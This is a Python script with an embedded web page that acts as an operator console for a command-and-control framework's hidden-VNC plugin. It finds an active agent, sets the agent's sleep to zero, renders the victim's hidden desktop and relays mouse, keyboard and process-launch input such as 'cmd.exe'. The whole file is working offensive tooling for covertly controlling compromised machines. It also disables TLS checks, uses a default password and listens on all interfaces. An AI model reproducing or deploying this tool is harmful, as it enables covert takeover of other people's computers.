#!/usr/bin/env python3
"""
HVNC Interactive Viewer — local web UI for the Tuoni HVNC command plugin.

Usage:
    python3 hvnc_viewer.py [--tuoni URL] [--user USER] [--pass PASS] [--agent GUID] [--cmd CMD_ID] [--port PORT]

Opens a browser with a canvas that renders the HVNC tiles and captures
mouse / keyboard input, forwarding it as command updates to Tuoni.
"""

import argparse, base64, hashlib, http.server, json, os, signal, ssl
import socketserver, sys, threading, time, urllib.error, urllib.request

# ── Tuoni API helpers ──────────────────────────────────────────────────

class TuoniAPI:
    def __init__(self, base_url, username, password):
        self.base = base_url.rstrip("/")
        self.username = username
        self.password = password
        self.token = None
        self._ctx = ssl.create_default_context()
        self._ctx.check_hostname = False
        self._ctx.verify_mode = ssl.CERT_NONE
        self._login()

    def _login(self):
        creds = base64.b64encode(f"{self.username}:{self.password}".encode()).decode()
        req = urllib.request.Request(
            f"{self.base}/api/v1/auth/login",
            method="POST",
            headers={"Authorization": f"Basic {creds}"},
        )
        with urllib.request.urlopen(req, context=self._ctx) as r:
            self.token = r.read().decode()

    def _req(self, method, path, body=None):
        headers = {"Authorization": f"Bearer {self.token}"}
        data = None
        if body is not None:
            headers["Content-Type"] = "application/json"
            data = json.dumps(body).encode()
        req = urllib.request.Request(
            f"{self.base}{path}", method=method, headers=headers, data=data
        )
        try:
            with urllib.request.urlopen(req, context=self._ctx) as r:
                return json.loads(r.read())
        except urllib.error.HTTPError as e:
            if e.code == 401:
                self._login()
                return self._req(method, path, body)
            raise

    def get_command(self, cmd_id):
        return self._req("GET", f"/api/v1/commands/{cmd_id}")

    def send_update(self, cmd_id, update_conf):
        return self._req("POST", f"/api/v1/commands/{cmd_id}/update",
                         {"updateConfiguration": update_conf})

    def list_active_agents(self):
        return self._req("GET", "/api/v1/agents/active")

    def list_agent_commands(self, guid):
        return self._req("GET", f"/api/v1/agents/{guid}/commands")

    def stop_command(self, cmd_id):
        return self._req("PUT", f"/api/v1/commands/{cmd_id}/stop")

    def send_command(self, agent_guid, template, configuration):
        return self._req("POST", f"/api/v1/agents/{agent_guid}/commands",
                         {"template": template, "configuration": configuration})

    def set_sleep(self, agent_guid, sleep_sec=0, jitter=0):
        return self.send_command(agent_guid,
                                 "shelldot.commands.native:global:sleep",
                                 {"sleep": sleep_sec, "sleepRandom": jitter})


# ── Viewer HTTP handler ───────────────────────────────────────────────

VIEWER_HTML = r"""<!DOCTYPE html>
<html><head>
<meta charset="utf-8">
<title>HVNC Viewer</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:#181818;color:#ccc;font-family:system-ui,sans-serif;overflow:hidden;display:flex;flex-direction:column;height:100vh}
#toolbar{background:#222;padding:6px 12px;display:flex;gap:12px;align-items:center;font-size:13px;border-bottom:1px solid #333}
#toolbar button{background:#333;color:#ccc;border:1px solid #555;padding:3px 10px;border-radius:3px;cursor:pointer;font-size:12px}
#toolbar button:hover{background:#444}
#toolbar .sep{width:1px;height:18px;background:#444}
#status{color:#0a0;font-weight:600}
#stats{color:#888;font-size:11px}
#viewport{flex:1;overflow:auto;display:flex;justify-content:center;align-items:flex-start;padding:8px}
canvas{cursor:crosshair;image-rendering:pixelated;background:#000;box-shadow:0 0 20px rgba(0,0,0,.5)}
</style>
</head><body>
<div id="toolbar">
  <span>HVNC</span>
  <span class="sep"></span>
  <span id="status">Connecting…</span>
  <span class="sep"></span>
  <span id="stats"></span>
  <span style="flex:1"></span>
  <button onclick="launchApp()">Launch App</button>
  <button onclick="sendKey('key',{vk_code:91,action:'press'})">⊞ Win</button>
  <button onclick="sendKey('key',{vk_code:13,action:'press'})">↵ Enter</button>
  <button onclick="stopHVNC()">Stop</button>
</div>
<div id="viewport">
  <canvas id="c"></canvas>
</div>
<script>
const canvas = document.getElementById('c');
const ctx = canvas.getContext('2d');
const statusEl = document.getElementById('status');
const statsEl = document.getElementById('stats');

let W = 0, H = 0;
let lastLineCount = 0;
let frameCount = 0;
let tileCount = 0;
let pollInterval = null;

async function api(method, path, body) {
  const opts = {method, headers: {'Content-Type': 'application/json'}};
  if (body) opts.body = JSON.stringify(body);
  const r = await fetch('/api' + path, opts);
  return r.json();
}

async function poll() {
  try {
    const data = await api('GET', '/frames?since=' + lastLineCount);
    if (data.error) { statusEl.textContent = data.error; statusEl.style.color='#f44'; return; }
    statusEl.textContent = 'Connected'; statusEl.style.color='#0a0';

    for (const msg of data.messages) {
      if (msg.t === 'status') {
        statusEl.textContent = msg.msg;
        continue;
      }
      if (msg.t === 'full' || msg.t === 'diff') {
        if (msg.w && msg.h && (msg.w !== W || msg.h !== H)) {
          W = msg.w; H = msg.h;
          canvas.width = W; canvas.height = H;
        }
        frameCount++;
        for (const tile of (msg.tiles || [])) {
          tileCount++;
          await renderTile(tile);
        }
      }
    }
    lastLineCount = data.lineCount;
    statsEl.textContent = `${W}×${H} | ${frameCount} frames | ${tileCount} tiles`;
  } catch (e) {
    statusEl.textContent = 'Poll error: ' + e.message;
    statusEl.style.color = '#f44';
  }
}

async function renderTile(tile) {
  try {
    const compressed = Uint8Array.from(atob(tile.d), c => c.charCodeAt(0));
    let raw;
    // Try decompressing — the data has a zlib header (0x78) so use DecompressionStream
    try {
      const ds = new DecompressionStream('deflate');
      const writer = ds.writable.getWriter();
      writer.write(compressed);
      writer.close();
      const reader = ds.readable.getReader();
      const chunks = [];
      while (true) {
        const {done, value} = await reader.read();
        if (done) break;
        chunks.push(value);
      }
      const totalLen = chunks.reduce((s, c) => s + c.length, 0);
      raw = new Uint8Array(totalLen);
      let off = 0;
      for (const c of chunks) { raw.set(c, off); off += c.length; }
    } catch {
      // If decompression fails, try raw inflate (strip 2-byte zlib header)
      try {
        const stripped = compressed.slice(2);
        const ds = new DecompressionStream('raw');
        const writer = ds.writable.getWriter();
        writer.write(stripped);
        writer.close();
        const reader = ds.readable.getReader();
        const chunks = [];
        while (true) {
          const {done, value} = await reader.read();
          if (done) break;
          chunks.push(value);
        }
        const totalLen = chunks.reduce((s, c) => s + c.length, 0);
        raw = new Uint8Array(totalLen);
        let off = 0;
        for (const c of chunks) { raw.set(c, off); off += c.length; }
      } catch {
        raw = compressed;
      }
    }

    // BGRA → RGBA
    const tw = tile.w, th = tile.h;
    const imgData = ctx.createImageData(tw, th);
    const pixels = imgData.data;
    for (let i = 0; i < tw * th; i++) {
      const si = i * 4;
      pixels[si]     = raw[si + 2]; // R ← B
      pixels[si + 1] = raw[si + 1]; // G
      pixels[si + 2] = raw[si];     // B ← R
      pixels[si + 3] = 255;         // A
    }
    ctx.putImageData(imgData, tile.x, tile.y);
  } catch (e) {
    console.warn('Tile render error:', e, tile.x, tile.y);
  }
}

// ── Input handling ──

function getCanvasPos(e) {
  const rect = canvas.getBoundingClientRect();
  const scaleX = W / rect.width;
  const scaleY = H / rect.height;
  return {
    x: Math.round((e.clientX - rect.left) * scaleX),
    y: Math.round((e.clientY - rect.top) * scaleY)
  };
}

const BUTTON_MAP = {0: 'left', 1: 'middle', 2: 'right'};

canvas.addEventListener('mousedown', e => {
  e.preventDefault();
  const pos = getCanvasPos(e);
  api('POST', '/update', {type: 'mouse', x: pos.x, y: pos.y, button: BUTTON_MAP[e.button] || 'left', action: 'down'});
});

canvas.addEventListener('mouseup', e => {
  e.preventDefault();
  const pos = getCanvasPos(e);
  api('POST', '/update', {type: 'mouse', x: pos.x, y: pos.y, button: BUTTON_MAP[e.button] || 'left', action: 'up'});
});

canvas.addEventListener('mousemove', e => {
  if (e.buttons === 0) return;
  const pos = getCanvasPos(e);
  api('POST', '/update', {type: 'mouse', x: pos.x, y: pos.y, action: 'move'});
});

canvas.addEventListener('dblclick', e => {
  e.preventDefault();
  const pos = getCanvasPos(e);
  api('POST', '/update', {type: 'mouse', x: pos.x, y: pos.y, button: 'left', action: 'dblclick'});
});

canvas.addEventListener('contextmenu', e => e.preventDefault());

document.addEventListener('keydown', e => {
  if (e.target.tagName === 'INPUT') return;
  e.preventDefault();
  const update = {type: 'key', action: 'down'};
  if (e.key.length === 1) update.char = e.key;
  else update.vk_code = mapVK(e);
  api('POST', '/update', update);
});

document.addEventListener('keyup', e => {
  if (e.target.tagName === 'INPUT') return;
  e.preventDefault();
  const update = {type: 'key', action: 'up'};
  if (e.key.length === 1) update.char = e.key;
  else update.vk_code = mapVK(e);
  api('POST', '/update', update);
});

function mapVK(e) {
  const map = {
    'Enter':13,'Backspace':8,'Tab':9,'Escape':27,'Delete':46,
    'ArrowUp':38,'ArrowDown':40,'ArrowLeft':37,'ArrowRight':39,
    'Home':36,'End':35,'PageUp':33,'PageDown':34,
    'F1':112,'F2':113,'F3':114,'F4':115,'F5':116,'F6':117,
    'F7':118,'F8':119,'F9':120,'F10':121,'F11':122,'F12':123,
    'Shift':16,'Control':17,'Alt':18,'Meta':91,'CapsLock':20,
    'Insert':45,'PrintScreen':44,'ScrollLock':145,'Pause':19,
    'NumLock':144
  };
  return map[e.key] || e.keyCode || 0;
}

function sendKey(type, data) { api('POST', '/update', data); }

function launchApp() {
  const cmd = prompt('Process to launch on hidden desktop:', 'cmd.exe');
  if (cmd) api('POST', '/update', {type: 'launch', cmd: cmd});
}

function stopHVNC() {
  if (confirm('Stop HVNC session?')) {
    api('POST', '/stop', {});
    statusEl.textContent = 'Stopped';
    statusEl.style.color = '#f44';
    clearInterval(pollInterval);
  }
}

// Start polling
pollInterval = setInterval(poll, 1500);
poll();
</script>
</body></html>"""


class ViewerHandler(http.server.BaseHTTPRequestHandler):
    tuoni: TuoniAPI = None
    cmd_id: int = 0

    def log_message(self, format, *args):
        pass  # silence access logs

    def _cors(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")

    def _json_response(self, data, code=200):
        body = json.dumps(data).encode()
        self.send_response(code)
        self._cors()
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_OPTIONS(self):
        self.send_response(204)
        self._cors()
        self.end_headers()

    def do_GET(self):
        if self.path == "/" or self.path == "/index.html":
            body = VIEWER_HTML.encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return

        if self.path.startswith("/api/frames"):
            try:
                since = 0
                if "since=" in self.path:
                    since = int(self.path.split("since=")[1])
                cmd = self.tuoni.get_command(self.cmd_id)
                result = cmd.get("result")
                if not result:
                    self._json_response({"messages": [], "lineCount": 0})
                    return
                child_results = result.get("childResults", [])
                output = ""
                for cr in child_results:
                    if cr.get("type") == "text" and cr.get("name") == "output":
                        output = cr.get("value", "")
                lines = [l for l in output.strip().split("\n") if l]
                new_lines = lines[since:]
                messages = []
                for line in new_lines:
                    try:
                        messages.append(json.loads(line))
                    except json.JSONDecodeError:
                        pass
                self._json_response({
                    "messages": messages,
                    "lineCount": len(lines),
                    "status": cmd.get("status", "?"),
                })
            except Exception as e:
                self._json_response({"error": str(e)}, 500)
            return

        self.send_response(404)
        self.end_headers()

    def do_POST(self):
        content_len = int(self.headers.get("Content-Length", 0))
        body = json.loads(self.rfile.read(content_len)) if content_len else {}

        if self.path == "/api/update":
            try:
                resp = self.tuoni.send_update(self.cmd_id, body)
                self._json_response({"ok": True})
            except Exception as e:
                self._json_response({"error": str(e)}, 500)
            return

        if self.path == "/api/stop":
            try:
                self.tuoni.stop_command(self.cmd_id)
                self._json_response({"ok": True})
            except Exception as e:
                self._json_response({"error": str(e)}, 500)
            return

        self.send_response(404)
        self.end_headers()


def auto_detect(tuoni):
    """Find an active HVNC command on any agent."""
    agents = tuoni.list_active_agents()
    for agent in agents:
        guid = agent["guid"]
        commands = tuoni.list_agent_commands(guid)
        # API returns a dict keyed by command ID
        items = commands.values() if isinstance(commands, dict) else commands
        for cmd in items:
            if cmd.get("commandTemplateName") == "hvnc" and cmd.get("status") == "ONGOING":
                return guid, cmd["id"]
    return None, None


def main():
    p = argparse.ArgumentParser(description="HVNC Interactive Viewer")
    p.add_argument("--tuoni", default="https://localhost:8443", help="Tuoni server URL")
    p.add_argument("--user", default="tuoni", help="Tuoni username")
    p.add_argument("--pass", dest="password", default="tuoni123", help="Tuoni password")
    p.add_argument("--agent", default=None, help="Agent GUID (auto-detect if omitted)")
    p.add_argument("--cmd", type=int, default=None, help="HVNC command ID (auto-detect if omitted)")
    p.add_argument("--port", type=int, default=8888, help="Local viewer port (default 8888)")
    args = p.parse_args()

    tuoni = TuoniAPI(args.tuoni, args.user, args.password)
    print(f"[+] Authenticated with Tuoni at {args.tuoni}")

    cmd_id = args.cmd
    agent_guid = args.agent
    if cmd_id is None:
        agent_guid, cmd_id = auto_detect(tuoni)
        if cmd_id is None:
            print("[-] No active HVNC command found. Send an HVNC command first.")
            sys.exit(1)
        print(f"[+] Found HVNC command {cmd_id} on agent {agent_guid}")
    else:
        print(f"[+] Using command ID {cmd_id}")
        if agent_guid:
            print(f"[+] Agent GUID: {agent_guid}")

    ViewerHandler.tuoni = tuoni
    ViewerHandler.cmd_id = cmd_id

    # Auto-set sleep 0 for real-time HVNC streaming
    if agent_guid:
        try:
            tuoni.set_sleep(agent_guid, 0, 0)
            print(f"[+] Set agent sleep to 0 for real-time streaming")
        except Exception as e:
            print(f"[!] Could not set sleep 0: {e}")

    with socketserver.TCPServer(("0.0.0.0", args.port), ViewerHandler) as httpd:
        httpd.allow_reuse_address = True
        url = f"http://127.0.0.1:{args.port}/"
        print(f"[+] HVNC Viewer running at {url}")
        print(f"[+] Open this URL in your browser to interact with the hidden desktop")
        print(f"[+] Press Ctrl+C to stop")
        try:
            httpd.serve_forever()
        except KeyboardInterrupt:
            print("\n[+] Viewer stopped")


if __name__ == "__main__":
    main()
